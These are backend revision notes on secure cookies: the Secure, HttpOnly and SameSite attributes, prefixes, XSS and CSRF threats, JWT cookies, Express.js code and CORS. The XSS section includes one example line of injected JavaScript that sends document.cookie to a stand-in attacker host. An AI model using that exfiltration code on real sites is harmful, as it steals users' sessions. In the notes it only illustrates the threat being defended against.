# Secure Cookies — Complete Backend Revision Notes

## 1. What are cookies?

A cookie is a small piece of data that a website asks the browser to store. The browser can automatically send that data back to the same website in later HTTP requests, subject to the cookie's scope and security rules.

HTTP is stateless: by default, the server does not automatically remember that two requests came from the same user. Cookies help applications maintain state, such as:

- Authentication sessions
- Shopping carts
- User preferences
- Language or theme settings
- CSRF tokens

A cookie is not inherently secure. Its security depends on how it is created, scoped, transmitted, and validated.

## 2. How cookies work

A typical cookie exchange:

1. The browser sends a request to the server.
2. The server responds with a `Set-Cookie` header.
3. The browser stores the cookie if it accepts the cookie and its attributes.
4. On a later matching request, the browser automatically sends the cookie in the `Cookie` request header.
5. The server reads and validates the cookie.

Example response:

```http
HTTP/1.1 200 OK
Set-Cookie: sessionId=abc123; HttpOnly; Secure; SameSite=Lax; Path=/
```

Later request:

```http
GET /profile HTTP/1.1
Host: example.com
Cookie: sessionId=abc123
```

Important distinction:

- `Set-Cookie` is a response header used by the server to create or update a cookie.
- `Cookie` is a request header sent by the browser containing applicable cookies.
- The browser does not send cookie attributes such as `HttpOnly` or `SameSite` back in the `Cookie` header. Those attributes are browser-side rules.

## 3. What is a secure cookie?

A secure cookie is a cookie configured to reduce the risk of exposure, theft, and misuse.

For authentication cookies, the most important attributes are:

- `Secure`
- `HttpOnly`
- `SameSite`

Other attributes, such as `Path`, `Domain`, `Max-Age`, and `Expires`, determine cookie scope and lifetime.

A strong baseline for a first-party authentication cookie is commonly:

```http
Set-Cookie: __Host-session=<opaque-value>; Path=/; Secure; HttpOnly; SameSite=Lax
```

Choose `SameSite` according to the application's cross-site requirements. `SameSite=None` is sometimes needed for cross-site use and must be paired with `Secure`.

## 4. Important cookie attributes

### 4.1 Secure

The `Secure` attribute tells the browser to send the cookie only over secure channels, normally HTTPS.

```http
Set-Cookie: token=abc; Secure
```

Why it matters:

- Reduces exposure of the cookie over unencrypted HTTP.
- Helps protect authentication credentials against network interception.
- Should be enabled for authentication cookies in production.

Important:
- `Secure` does not encrypt the cookie value itself.
- It does not protect against XSS or a compromised endpoint.
- Use HTTPS across the entire production site.
- Local development on `localhost` has browser-specific secure-context behavior; do not weaken production settings just to accommodate local development.

### 4.2 HttpOnly

The `HttpOnly` attribute prevents JavaScript running in the browser from reading the cookie through APIs such as `document.cookie`.

```http
Set-Cookie: token=abc; HttpOnly
```

Why it matters:

- Makes it harder for injected JavaScript to steal the cookie value directly.
- Is particularly useful for session IDs and authentication tokens.
- Reduces the impact of some XSS attacks.

Important:
- `HttpOnly` does not stop the browser from sending the cookie with matching requests.
- It does not prevent XSS itself.
- Malicious JavaScript may still perform actions as the user from the compromised page, even if it cannot read the cookie.
- It does not prevent CSRF.

### 4.3 SameSite

The `SameSite` attribute controls whether a browser sends a cookie with requests initiated from a different site. It is an important defense against many cross-site request forgery (CSRF) scenarios.

There are three commonly used values.

#### SameSite=Strict

```http
Set-Cookie: session=abc; SameSite=Strict
```

- Cookie is sent only in same-site contexts.
- Provides strong cross-site request restrictions.
- Can cause friction when a user follows an external link to the site because the cookie may not accompany the initial navigation.
- Useful when strict behavior is compatible with the user experience.

#### SameSite=Lax

```http
Set-Cookie: session=abc; SameSite=Lax
```

- Cookie is generally sent in same-site requests.
- It is also generally sent on cross-site top-level navigations using safe methods, such as a normal link navigation with `GET`.
- It is generally withheld from cross-site subrequests and cross-site form submissions using unsafe methods such as `POST`.
- Often a practical default for first-party web authentication.

Browser behavior has details and exceptions, so do not treat `Lax` as a complete CSRF solution.

#### SameSite=None

```http
Set-Cookie: session=abc; SameSite=None; Secure
```

- Allows the cookie in cross-site contexts, subject to browser privacy controls and third-party-cookie policies.
- Required for some cross-site integrations, embedded applications, or cross-site authentication flows.
- Must be used with `Secure` in modern browsers.
- Increases CSRF exposure, so use appropriate CSRF defenses.

#### Comparison

| Attribute | Cross-site behavior | Typical use |
|---|---|---|
| Strict | Restricts cookie to same-site contexts | Strongest restriction when UX permits |
| Lax | Allows same-site and certain top-level safe navigations | Common first-party default |
| None | Allows cross-site cookie use, subject to browser policy | Genuine cross-site requirements; requires Secure |

**Site is not exactly the same as origin.** An origin includes scheme, host, and port. A site is based on the scheme and registrable domain. Two subdomains can be same-site while still being different origins.

### 4.4 Domain

The `Domain` attribute controls which hosts may receive the cookie.

```http
Set-Cookie: token=abc; Domain=example.com
```

- A cookie without `Domain` is host-only: it is sent only to the host that set it.
- Setting `Domain=example.com` can make it available to that domain and eligible subdomains, such as `api.example.com` and `app.example.com`.
- A server cannot set a cookie for an unrelated domain.
- Omitting `Domain` is generally safer because it limits the cookie's scope.

Avoid setting a broad parent domain unless sharing across subdomains is genuinely required.

### 4.5 Path

The `Path` attribute controls the URL paths for which the browser sends a cookie.

```http
Set-Cookie: token=abc; Path=/
```

- `Path=/` makes the cookie available across paths on the host.
- `Path=/admin` restricts it to matching paths under `/admin`.
- It is a delivery-scope mechanism, not a strong security boundary between applications on the same host.

For a site-wide authentication cookie, `Path=/` is common.

### 4.6 Expires

`Expires` sets an absolute expiration date and time.

```http
Set-Cookie: preference=dark; Expires=Wed, 31 Dec 2027 23:59:59 GMT
```

After expiry, the browser should no longer send the cookie.

### 4.7 Max-Age

`Max-Age` sets the cookie lifetime in seconds from the time it is received.

```http
Set-Cookie: session=abc; Max-Age=3600
```

This example gives the cookie a one-hour lifetime.

- `Max-Age=3600` means 3,600 seconds.
- `Max-Age=0` or a negative value expires the cookie immediately.
- When both `Max-Age` and `Expires` are present, `Max-Age` takes precedence in modern cookie handling.

A cookie with neither `Expires` nor `Max-Age` is generally a session cookie. Session-cookie lifetime can vary with browser session restoration behavior.

### 4.8 Priority

The `Priority` attribute (`Low`, `Medium`, or `High`) is a Chromium-supported hint that can influence which cookies are removed first when the browser needs to evict cookies. It is not an authentication or access-control feature and is not uniformly supported.

### 4.9 Partitioned

The `Partitioned` attribute is used with cookie partitioning, allowing a cookie to be stored in a separate partition for each top-level site in supporting browsers.

```http
Set-Cookie: widgetSession=abc; Secure; SameSite=None; Partitioned
```

It is relevant to some embedded and third-party contexts. Browser support and privacy behavior vary. It does not replace normal authentication or CSRF protections.

## 5. Cookie prefixes

Cookie prefixes let browsers enforce additional restrictions when the cookie is set correctly.

### `__Secure-`

A cookie with this prefix must be set from a secure context and include the `Secure` attribute.

```http
Set-Cookie: __Secure-token=abc; Secure; HttpOnly; Path=/
```

### `__Host-`

A cookie with this prefix must:

- Be set from a secure context.
- Include `Secure`.
- Include `Path=/`.
- Not include a `Domain` attribute.

```http
Set-Cookie: __Host-session=abc; Secure; HttpOnly; Path=/; SameSite=Lax
```

`__Host-` is particularly useful for host-only session cookies because it prevents a parent-domain cookie from being used for that prefixed cookie name.

## 6. Cookie security threats

### 6.1 Cross-Site Scripting (XSS)

XSS occurs when an attacker manages to execute malicious JavaScript in a victim's browser in the context of a trusted website.

Example of an unsafe situation:

```javascript
// Malicious script injected into a vulnerable page
fetch("https://attacker.example/steal?cookie=" + document.cookie);
```

If an authentication cookie is not `HttpOnly`, JavaScript may be able to read it.

Protection:
- Set `HttpOnly` on authentication cookies.
- Escape or safely render untrusted content.
- Avoid unsafe DOM operations.
- Use a well-configured Content Security Policy (CSP).
- Validate and sanitize input where appropriate.

Remember: `HttpOnly` reduces direct cookie theft through JavaScript, but it does not fix the XSS vulnerability. XSS can still perform actions through the user's browser.

### 6.2 Cross-Site Request Forgery (CSRF)

CSRF occurs when an attacker causes a user's browser to send an unwanted request to a website where the user is already authenticated.

Why cookies are relevant:
- Browsers automatically attach matching cookies to requests.
- An attacker may try to cause a victim's browser to submit a state-changing request.

Example scenario:

1. A user logs in to `bank.example`.
2. The browser stores the authentication cookie.
3. The user visits an attacker-controlled website.
4. That website tries to cause the browser to submit a request to `bank.example`.
5. If the request is accepted without sufficient protection, an unwanted action may occur.

Protection:
- Use an appropriate `SameSite` setting.
- Use CSRF tokens for state-changing requests where needed.
- Validate `Origin` and, where appropriate, `Referer`.
- Do not use `GET` requests for state-changing operations.
- Apply authorization and normal server-side validation to every request.

`HttpOnly` does not prevent CSRF. `SameSite` helps, but its suitability depends on the application and browser context.

### 6.3 Session hijacking

Session hijacking occurs when an attacker obtains a valid session identifier and uses it to impersonate the user.

Possible causes:
- Cookie theft through XSS.
- Transmission over unencrypted HTTP.
- Malware or a compromised device.
- Leaked logs, URLs, or application data.
- Weak session identifiers.

Protection:
- Use HTTPS and `Secure`.
- Use `HttpOnly`.
- Generate unpredictable session identifiers.
- Keep session lifetimes appropriate.
- Rotate session IDs after login and privilege changes.
- Invalidate sessions on logout and relevant security events.
- Never log raw session IDs or authentication tokens.

### 6.4 Cookie tossing and overly broad scope

A less-trusted subdomain may try to set cookies for a parent domain, potentially causing cookie collisions or confusing server-side parsing.

Protection:
- Prefer host-only cookies by omitting `Domain`.
- Consider the `__Host-` prefix.
- Avoid ambiguous duplicate cookie names across paths or domains.
- Parse cookies carefully and reject unexpected values.

## 7. Cookies and JWT authentication

A JWT (JSON Web Token) is a token format. A cookie is a browser storage and transport mechanism. They are not the same thing.

A JWT can be:
- Stored in JavaScript-accessible storage.
- Stored in an `HttpOnly` cookie.
- Used outside browsers, such as in an `Authorization` header.

For browser-based authentication, storing a token in an `HttpOnly`, `Secure` cookie can reduce the risk of direct token theft by injected JavaScript.

Typical flow:

1. User submits login credentials.
2. Server validates the credentials.
3. Server creates a signed access token or session.
4. Server sends it in a cookie using `Set-Cookie`.
5. Browser stores the cookie.
6. Browser automatically sends the cookie with matching requests.
7. Server verifies the token or looks up the session.
8. Server authorizes the requested action.

Example:

```http
Set-Cookie: __Host-accessToken=<signed-token>; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=900
```

The server must still verify the token's signature, expiry, issuer, audience, and other relevant claims. A cookie does not make a JWT trustworthy by itself.

### Access token and refresh token

A common design uses two credentials:

- **Access token:** short-lived credential used to access protected resources.
- **Refresh token:** longer-lived credential used to obtain a new access token.

Possible design:
- Keep the access token short-lived.
- Store refresh credentials in an `HttpOnly`, `Secure` cookie.
- Rotate refresh tokens when they are used.
- Track refresh-token/session state server-side so stolen or reused credentials can be revoked.
- Revoke the session on logout.

The exact storage design depends on the threat model and application architecture. Long-lived refresh credentials require especially careful protection.

## 8. Implementing secure cookies in Express.js

Install the relevant packages:

```bash
npm install express cookie-parser jsonwebtoken
```

### 8.1 Configure cookie parsing

```javascript
import express from "express";
import cookieParser from "cookie-parser";

const app = express();

app.use(express.json());
app.use(cookieParser());
```

`cookie-parser` parses the incoming `Cookie` header and makes parsed cookies available through `req.cookies`.

### 8.2 Set a secure authentication cookie

```javascript
const isProduction = process.env.NODE_ENV === "production";

const cookieOptions = {
    httpOnly: true,
    secure: isProduction,
    sameSite: "lax",
    path: "/",
    maxAge: 15 * 60 * 1000
};

res.cookie("accessToken", token, cookieOptions);
```

Explanation:

- `httpOnly: true` prevents JavaScript from reading the cookie.
- `secure: true` sends it only over secure connections.
- `sameSite: "lax"` provides a useful first-party baseline.
- `path: "/"` makes it available across the host's paths.
- `maxAge` is expressed in milliseconds by Express's cookie API.

For a production-only authentication cookie, use `secure: true`. The example uses an environment switch so local HTTP development can work; production must run over HTTPS.

### 8.3 Read the cookie

```javascript
app.get("/profile", (req, res) => {
    const token = req.cookies.accessToken;

    if (!token) {
        return res.status(401).json({
            message: "Authentication required"
        });
    }

    // Verify the token or validate the associated session.
    return res.json({ message: "Cookie received" });
});
```

Never trust a token just because it exists in `req.cookies`. Verify it cryptographically or validate the server-side session before authenticating the user.

### 8.4 Verify a JWT from a cookie

```javascript
import jwt from "jsonwebtoken";

function authenticate(req, res, next) {
    const token = req.cookies.accessToken;

    if (!token) {
        return res.status(401).json({
            message: "Authentication required"
        });
    }

    try {
        const decoded = jwt.verify(token, process.env.JWT_SECRET, {
            algorithms: ["HS256"]
        });

        req.user = decoded;
        next();
    } catch (error) {
        return res.status(401).json({
            message: "Invalid or expired token"
        });
    }
}
```

Use a strong secret stored in environment configuration or a secrets manager. Explicitly allow only the algorithms your application expects. Validate relevant claims and perform authorization separately.

### 8.5 Clear a cookie during logout

```javascript
app.post("/logout", (req, res) => {
    res.clearCookie("accessToken", {
        httpOnly: true,
        secure: process.env.NODE_ENV === "production",
        sameSite: "lax",
        path: "/"
    });

    return res.status(200).json({
        message: "Logged out successfully"
    });
});
```

Important:
- Cookie deletion is performed by sending an expired cookie with the same name and matching scope.
- Keep the relevant `Path` and `Domain` settings consistent with the original cookie.
- Do not set a new positive `maxAge` when clearing it.
- If the cookie represents a server-side session or refresh token, invalidate that session/token on the server too. Clearing the browser cookie alone does not revoke a copied credential.

### 8.6 Use a `__Host-` cookie in production

```javascript
res.cookie("__Host-session", sessionId, {
    httpOnly: true,
    secure: true,
    sameSite: "lax",
    path: "/",
    maxAge: 60 * 60 * 1000
});
```

Do not specify `domain` for a `__Host-` cookie. The `Path=/` and `Secure` requirements must be satisfied.

## 9. Cross-origin frontend and backend configuration

Suppose:
- Frontend: `https://app.example.com`
- Backend: `https://api.example.com`

These are different origins, even though they are generally same-site.

Frontend request:

```javascript
const response = await fetch("https://api.example.com/profile", {
    method: "GET",
    credentials: "include"
});
```

Backend CORS configuration:

```javascript
import cors from "cors";

app.use(cors({
    origin: "https://app.example.com",
    credentials: true
}));
```

Important:
- The frontend must opt into credentialed requests, for example with `credentials: "include"` in Fetch.
- The server must return `Access-Control-Allow-Credentials: true`.
- The server must return the specific allowed origin, not `*`, for credentialed CORS requests.
- CORS controls whether browser JavaScript can access cross-origin responses. It is not a replacement for authentication, authorization, or CSRF protection.
- Cross-origin does not automatically mean cross-site. `SameSite` is based on site context, not simply origin.
- If frontend and backend are genuinely cross-site, cookies generally need `SameSite=None; Secure`, and browser third-party-cookie restrictions may still block them.

For Axios:

```javascript
axios.get("https://api.example.com/profile", {
    withCredentials: true
});
```

### Reverse proxies and Express

When Express runs behind a trusted reverse proxy that terminates HTTPS, configure Express's proxy trust correctly if the application relies on forwarded protocol information or secure-session behavior.

Example:

```javascript
app.set("trust proxy", 1);
```

The correct value depends on the actual proxy topology. Trust only known proxies; an overly broad trust configuration can allow spoofed forwarded headers.

## 10. Common mistakes

1. **Using `HttpOnly` but forgetting `Secure`:** the cookie may be exposed over HTTP.
2. **Using `Secure` but forgetting `HttpOnly`:** browser JavaScript may read the cookie.
3. **Assuming `HttpOnly` prevents CSRF:** it does not.
4. **Using `SameSite=None` without `Secure`:** modern browsers reject this combination.
5. **Using `Domain` too broadly:** more hosts can receive the cookie than necessary.
6. **Assuming CORS prevents CSRF:** CORS is not a general CSRF defense.
7. **Only deleting the cookie on logout:** a copied token or server-side session may remain valid.
8. **Not validating JWTs:** a cookie's presence does not prove authentication.
9. **Putting sensitive data directly in a cookie:** cookie values are not automatically encrypted.
10. **Storing tokens in URLs:** URLs can leak through browser history, logs, analytics, and referrer data.
11. **Using long-lived access tokens without revocation:** a stolen token may remain useful until it expires.
12. **Trusting all proxies:** this can undermine assumptions about HTTPS and forwarded headers.

## 11. Cookie security checklist

For a typical first-party authentication cookie:

- [ ] Serve the application over HTTPS.
- [ ] Set `Secure`.
- [ ] Set `HttpOnly`.
- [ ] Choose `SameSite` deliberately; `Lax` is a common starting point.
- [ ] Prefer omitting `Domain` to create a host-only cookie.
- [ ] Set an intentional `Path`, commonly `/`.
- [ ] Set an appropriate expiration or `Max-Age`.
- [ ] Consider the `__Host-` prefix where its restrictions fit.
- [ ] Validate the session or JWT on every protected request.
- [ ] Implement CSRF defenses appropriate to the application.
- [ ] Rotate session identifiers after authentication or privilege changes.
- [ ] Invalidate server-side sessions or refresh credentials on logout.
- [ ] Never log raw authentication cookies or tokens.
- [ ] Keep secrets out of source control.
- [ ] Test behavior in the browsers and deployment topology you support.

## 12. Important distinctions

| Concept | Meaning |
|---|---|
| Cookie | Browser-managed data sent with matching requests |
| `Set-Cookie` | Response header that sets or updates a cookie |
| `Cookie` | Request header containing cookie name/value pairs |
| `Secure` | Restricts sending to secure connections |
| `HttpOnly` | Prevents JavaScript access through browser cookie APIs |
| `SameSite` | Controls cookie sending in cross-site contexts |
| `Domain` | Controls eligible hosts |
| `Path` | Controls eligible URL paths |
| `Expires` / `Max-Age` | Controls cookie lifetime |
| JWT | A token format, not a cookie |
| Session ID | An identifier used to look up server-side session state |
| CORS | Browser policy governing cross-origin response access |
| CSRF | An attack that abuses the browser's automatic credential sending |
| XSS | Injection that causes attacker-controlled script to execute in a trusted page |

## 13. Final mental model

Think about the three most important security attributes this way:

- `Secure` → **Where can the browser send the cookie?** Only over secure connections.
- `HttpOnly` → **Can page JavaScript read the cookie?** No, not through normal browser cookie APIs.
- `SameSite` → **When should the browser send the cookie in cross-site situations?** It controls cross-site sending behavior.

These attributes solve different problems and should be considered together. None of them alone makes an authentication system completely secure.

A secure authentication design also needs HTTPS, safe application code, server-side token/session validation, authorization, appropriate CSRF defenses, sensible expiration, and revocation.

## 14. Revision questions

1. What is a cookie, and why is it useful in stateless HTTP?
2. What is the difference between `Set-Cookie` and `Cookie`?
3. What does the `Secure` attribute protect against?
4. Why should authentication cookies usually be `HttpOnly`?
5. Does `HttpOnly` prevent CSRF? Why?
6. Explain the difference between `SameSite=Strict`, `Lax`, and `None`.
7. Why must `SameSite=None` be paired with `Secure`?
8. What is the difference between a host-only cookie and a cookie with `Domain`?
9. What is the difference between `Expires` and `Max-Age`?
10. What restrictions apply to the `__Host-` prefix?
11. Why is a JWT not the same thing as a cookie?
12. Why is clearing a cookie alone insufficient to revoke a copied server-side session credential?
13. Why does credentialed CORS require an explicit allowed origin instead of `*`?
14. Why is CORS not a substitute for CSRF protection?
15. What should happen to a refresh token when it is rotated or a user logs out?

---

**Core takeaway:** A secure cookie is not just a cookie with one flag. It is a browser credential configured with appropriate transport, JavaScript-access, cross-site, scope, and lifetime restrictions, backed by correct server-side authentication and authorization.
